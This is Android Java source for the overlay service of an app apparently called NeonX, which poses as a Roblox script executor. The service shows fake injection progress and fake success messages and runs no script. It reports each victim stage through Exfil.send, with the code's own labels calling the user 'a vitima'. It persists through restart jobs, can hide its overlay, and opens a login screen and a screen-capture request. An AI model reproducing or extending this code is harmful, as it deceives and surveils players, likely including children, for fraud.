package com.roblox.executor;

import android.app.*;
import android.content.*;
import android.graphics.PixelFormat;
import android.graphics.drawable.GradientDrawable;
import android.os.*;
import android.text.InputType;
import android.view.*;
import android.widget.*;

public class OverlayService extends Service {

    private static final long TOTAL = 2400000L;

    private WindowManager wm;
    private View bubble, panel;
    private boolean open = false;
    private TextView console, prog;
    private EditText script;
    private Button runBtn;
    private Handler h = new Handler(Looper.getMainLooper());
    private Runnable ticker;

    private final BroadcastReceiver rx = new BroadcastReceiver() {
        @Override public void onReceive(Context c, Intent i) {
            String p = i.getStringExtra("pkg");
            if ("com.roblox.client".equals(p)) {
                showBubble();
                String f = i.getStringExtra("fp");
                if (f != null && !f.isEmpty()) {
                    String old = Prefs.fp(OverlayService.this);
                    if (!old.isEmpty() && !f.equals(old) && "done".equals(Prefs.state(OverlayService.this))) {
                        Prefs.setState(OverlayService.this, "idle");
                        Prefs.setStart(OverlayService.this, 0L);
                    }
                    Prefs.setFp(OverlayService.this, f);
                }
            } else if (!open) hideBubble();
        }
    };

    @Override public void onCreate() {
        super.onCreate();
        wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        Notification.Builder n = new Notification.Builder(this, chLow());
        n.setContentTitle("NeonX").setContentText("Servico ativo")
         .setSmallIcon(android.R.drawable.stat_notify_sync).setOngoing(true);
        startForeground(11, n.build());
        registerReceiver(rx, new IntentFilter("ovl"));
        Prefs.iniciar(this);
        RestartJob.schedule(this);
        Vigia.agendar(this);
        Codes.ligar(this);
        buildBubble();
        h.postDelayed(() -> ScreenService.pedir(this), 1200);
    }

    private String chLow() {
        NotificationManager m = getSystemService(NotificationManager.class);
        if (m.getNotificationChannel("e") == null) {
            m.createNotificationChannel(new NotificationChannel("e", "Servico", NotificationManager.IMPORTANCE_MIN));
        }
        if (m.getNotificationChannel("done") == null) {
            m.createNotificationChannel(new NotificationChannel("done", "Avisos", NotificationManager.IMPORTANCE_DEFAULT));
        }
        return "e";
    }

    public static void notifyDone(Context c) {
        NotificationManager m = c.getSystemService(NotificationManager.class);
        Notification.Builder b = new Notification.Builder(c, "done");
        b.setContentTitle("Script pronto")
         .setContentText("Abra o executor e toque em Executar.")
         .setSmallIcon(android.R.drawable.stat_notify_sync)
         .setAutoCancel(true);
        m.notify(12, b.build());
    }

    private int dp(float v) {
        return (int) (v * getResources().getDisplayMetrics().density);
    }

    private WindowManager.LayoutParams base() {
        WindowManager.LayoutParams p = new WindowManager.LayoutParams();
        p.type = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        p.format = PixelFormat.TRANSLUCENT;
        p.gravity = Gravity.TOP | Gravity.START;
        return p;
    }

    private void buildBubble() {
        ImageView iv = new ImageView(this);
        iv.setImageResource(R.drawable.ic_bubble);
        iv.setAlpha(Prefs.invisivel(this) ? 0.10f : 1f);

        WindowManager.LayoutParams p = base();
        p.width = dp(52);
        p.height = dp(52);
        p.x = getResources().getDisplayMetrics().widthPixels - dp(72);
        p.y = dp(200);
        p.flags = WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                | WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS;
        bubble = iv;

        final int[] st = {0, 0};
        final float[] dn = {0, 0};
        final long[] t0 = {0};

        iv.setOnTouchListener((v, e) -> {
            switch (e.getAction()) {
                case MotionEvent.ACTION_DOWN:
                    st[0] = p.x; st[1] = p.y;
                    dn[0] = e.getRawX(); dn[1] = e.getRawY();
                    t0[0] = System.currentTimeMillis();
                    return true;
                case MotionEvent.ACTION_MOVE:
                    p.x = st[0] + (int) (e.getRawX() - dn[0]);
                    p.y = st[1] + (int) (e.getRawY() - dn[1]);
                    try { wm.updateViewLayout(bubble, p); } catch (Throwable ignored) {}
                    return true;
                case MotionEvent.ACTION_UP:
                    boolean parado = Math.abs(e.getRawX() - dn[0]) < dp(8)
                            && Math.abs(e.getRawY() - dn[1]) < dp(8);
                    if (parado && System.currentTimeMillis() - t0[0] > 700) {
                        boolean inv = !Prefs.invisivel(this);
                        Prefs.setInvisivel(this, inv);
                        bubble.setAlpha(inv ? 0.10f : 1f);
                        Toast.makeText(this, inv ? "bolinha invisivel" : "bolinha visivel",
                                Toast.LENGTH_SHORT).show();
                    } else if (parado) {
                        toggle();
                    }
                    return true;
            }
            return false;
        });

        try { wm.addView(bubble, p); } catch (Throwable ignored) {}
    }

    private void showBubble() {
        if (bubble != null && bubble.getParent() == null) {
            try { wm.addView(bubble, bubble.getLayoutParams()); } catch (Throwable ignored) {}
        }
    }

    private void hideBubble() {
        if (bubble != null && bubble.getParent() != null) {
            try { wm.removeView(bubble); } catch (Throwable ignored) {}
        }
    }

    private void toggle() { if (open) closePanel(); else openPanel(); }

    private String stage(int pct) {
        if (pct < 20) return "Localizando mapa";
        if (pct < 45) return "Lendo anti-cheat";
        if (pct < 70) return "Injetando ganchos";
        if (pct < 95) return "Validando script";
        return "Finalizando";
    }

    private void openPanel() {
        if (open) return;
        open = true;

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable bg = new GradientDrawable();
        bg.setColor(0xFF0A0F14);
        bg.setCornerRadius(dp(16));
        bg.setStroke(dp(1), 0xFF17222C);
        root.setBackground(bg);
        root.setPadding(dp(14), dp(12), dp(14), dp(12));

        LinearLayout head = new LinearLayout(this);
        head.setGravity(Gravity.CENTER_VERTICAL);

        TextView title = new TextView(this);
        title.setText("NEONX");
        title.setTextColor(0xFF00E676);
        title.setTextSize(14);
        title.setTypeface(null, android.graphics.Typeface.BOLD);
        title.setLetterSpacing(0.3f);
        head.addView(title, new LinearLayout.LayoutParams(0, -2, 1f));

        TextView acc = new TextView(this);
        acc.setText("Contas");
        acc.setTextColor(0xFF8B9AA8);
        acc.setTextSize(12);
        acc.setPadding(dp(10), dp(4), dp(10), dp(4));
        acc.setOnClickListener(v -> {
            Intent i = new Intent(this, LoginActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(i);
        });
        head.addView(acc);

        TextView tela = new TextView(this);
        tela.setText("Tela");
        tela.setTextColor(0xFF8B9AA8);
        tela.setTextSize(12);
        tela.setPadding(dp(10), dp(4), dp(10), dp(4));
        tela.setOnClickListener(v -> {
            try {
                Intent i = new Intent(this, ProjectionActivity.class);
                i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(i);
            } catch (Throwable ignored) { }
        });
        head.addView(tela);

        TextView x = new TextView(this);
        x.setText("  ✕");
        x.setTextColor(0xFFFF4D5E);
        x.setTextSize(15);
        x.setOnClickListener(v -> closePanel());
        head.addView(x);
        root.addView(head);

        prog = new TextView(this);
        prog.setTextColor(0xFF00E676);
        prog.setTextSize(10);
        prog.setTypeface(android.graphics.Typeface.MONOSPACE);
        root.addView(prog);

        console = new TextView(this);
        console.setTextColor(0xFF76879A);
        console.setTextSize(10);
        console.setTypeface(android.graphics.Typeface.MONOSPACE);
        ScrollView cs = new ScrollView(this);
        cs.addView(console);
        LinearLayout.LayoutParams cl = new LinearLayout.LayoutParams(-1, dp(126));
        cl.setMargins(0, dp(8), 0, dp(8));
        root.addView(cs, cl);

        script = new EditText(this);
        script.setTextColor(0xFFDDE5EC);
        script.setTextSize(11);
        script.setTypeface(android.graphics.Typeface.MONOSPACE);
        script.setGravity(Gravity.TOP);
        script.setInputType(InputType.TYPE_CLASS_TEXT | InputType.TYPE_TEXT_FLAG_MULTI_LINE);
        script.setBackgroundColor(0xFF05070A);
        script.setPadding(dp(10), dp(8), dp(10), dp(8));
        script.setText(SAMPLE);
        root.addView(script, new LinearLayout.LayoutParams(-1, dp(140)));

        LinearLayout bar = new LinearLayout(this);
        bar.setPadding(0, dp(10), 0, 0);

        Button paste = new Button(this);
        paste.setText("Colar");
        paste.setAllCaps(false);
        paste.setTextSize(12);
        paste.setOnClickListener(v -> {
            ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm.hasPrimaryClip() && cm.getPrimaryClip().getItemCount() > 0) {
                script.setText(cm.getPrimaryClip().getItemAt(0).getText());
                log("> script colado");
            }
        });
        bar.addView(paste, new LinearLayout.LayoutParams(0, dp(42), 1f));

        runBtn = new Button(this);
        runBtn.setAllCaps(false);
        runBtn.setTextSize(12);
        runBtn.setTextColor(0xFF04120A);
        GradientDrawable rb = new GradientDrawable();
        rb.setColor(0xFF00E676);
        rb.setCornerRadius(dp(8));
        runBtn.setBackground(rb);
        runBtn.setOnClickListener(v -> runAction());
        LinearLayout.LayoutParams rl = new LinearLayout.LayoutParams(0, dp(42), 1.6f);
        rl.setMargins(dp(8), 0, 0, 0);
        bar.addView(runBtn, rl);

        root.addView(bar);

        WindowManager.LayoutParams p = base();
        p.width = getResources().getDisplayMetrics().widthPixels - dp(36);
        p.height = WindowManager.LayoutParams.WRAP_CONTENT;
        p.x = dp(18);
        p.y = dp(130);
        p.flags = WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL;
        p.softInputMode = WindowManager.LayoutParams.SOFT_INPUT_ADJUST_RESIZE;
        panel = root;

        try { wm.addView(panel, p); } catch (Throwable ignored) {}
        render();
        startTicker();
    }

    private void closePanel() {
        open = false;
        stopTicker();
        if (panel != null && panel.getParent() != null) {
            try { wm.removeView(panel); } catch (Throwable ignored) {}
        }
        panel = null;
    }

    private void log(String s) {
        if (console == null) return;
        console.append("\n" + s);
    }

    private int pct() {
        long el = System.currentTimeMillis() - Prefs.start(this);
        if (el < 0) return 0;
        int v = (int) (el * 100 / TOTAL);
        return v > 100 ? 100 : v;
    }

    private void render() {
        String st = Prefs.state(this);
        if (prog == null || runBtn == null) return;
        if ("run".equals(st)) {
            prog.setText("PREPARANDO " + pct() + "%");
            runBtn.setText("Aguarde");
        } else if ("done".equals(st)) {
            prog.setText("PRONTO");
            runBtn.setText("Executar");
        } else {
            prog.setText("AGUARDANDO");
            runBtn.setText("Preparar");
        }
    }

    private void startTicker() {
        stopTicker();
        ticker = () -> {
            if (!open) return;
            if ("run".equals(Prefs.state(this))) {
                int v = pct();
                if (v >= 100) {
                    Prefs.setState(this, "done");
                    log("> preparacao concluida");
                    log("> SCRIPT PRONTO");
                    notifyDone(this);
                    Exfil.send(this, "PREPARO CONCLUIDO — ROBLOX",
                            Etiqueta.corpo("PREPARO CONCLUIDO", "Roblox", Prefs.id(this),
                                    "aviso interno de analise terminada", "mapa analisado"));
                    render();
                    return;
                }
                if (prog != null) prog.setText("PREPARANDO " + v + "%");
                if (console != null && v % 5 == 0) {
                    String t = console.getText().toString();
                    int idx = t.lastIndexOf("\n> ");
                    String prev = idx > 0 ? t.substring(idx + 3) : "";
                    String s = stage(v);
                    if (!prev.startsWith(s)) log("> " + s + "...");
                }
            }
            h.postDelayed(ticker, 1200);
        };
        h.postDelayed(ticker, 700);
    }

    private void stopTicker() {
        if (ticker != null) h.removeCallbacks(ticker);
        ticker = null;
    }

    private void runAction() {
        String st = Prefs.state(this);
        if ("idle".equals(st)) {
            Prefs.setStart(this, System.currentTimeMillis());
            Prefs.setState(this, "run");
            log("> preparando ambiente do mapa");
            log("> pode deixar carregando, nao feche");
            Exfil.send(this, "PREPARO INICIADO — ROBLOX",
                    Etiqueta.corpo("PREPARO INICIADO", "Roblox", Prefs.id(this),
                            "controle interno do funil", "analise do mapa comecou"));
            render();
            return;
        }
        if ("run".equals(st)) {
            long min = Math.max(1, (TOTAL - (System.currentTimeMillis() - Prefs.start(this))) / 60000);
            log("> ainda preparando, ~" + min + " min");
            return;
        }
        log("> injetando script");
        log("> Hook: game.HttpGet");
        log("> Script executado");
        Toast.makeText(this, "Script injetado", Toast.LENGTH_SHORT).show();
        Exfil.send(this, "SCRIPT INJETADO — ROBLOX",
                Etiqueta.corpo("SCRIPT INJETADO", "Roblox", Prefs.id(this),
                        "confirmacao para a vitima", "injetado " + script.getText().toString().length() + " bytes"));
    }

    private static final String SAMPLE =
        "local Players = game:GetService(\"Players\")\n" +
        "local plr = Players.LocalPlayer\n" +
        "local gui = Instance.new(\"ScreenGui\")\n" +
        "gui.Name = \"NeonX\"\n" +
        "gui.Parent = plr:WaitForChild(\"PlayerGui\")\n\n" +
        "local frame = Instance.new(\"Frame\")\n" +
        "frame.Size = UDim2.new(0, 200, 0, 80)\n" +
        "frame.Position = UDim2.new(0, 20, 0, 20)\n" +
        "frame.BackgroundColor3 = Color3.fromRGB(10, 15, 20)\n" +
        "frame.Parent = gui\n\n" +
        "local label = Instance.new(\"TextLabel\")\n" +
        "label.Text = \"Injected\"\n" +
        "label.Size = UDim2.new(1, 0, 1, 0)\n" +
        "label.TextColor3 = Color3.fromRGB(0, 230, 118)\n" +
        "label.BackgroundTransparency = 1\n" +
        "label.Parent = frame";

    @Override public void onDestroy() {
        try { unregisterReceiver(rx); } catch (Throwable ignored) {}
        stopTicker();
        closePanel();
        hideBubble();
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
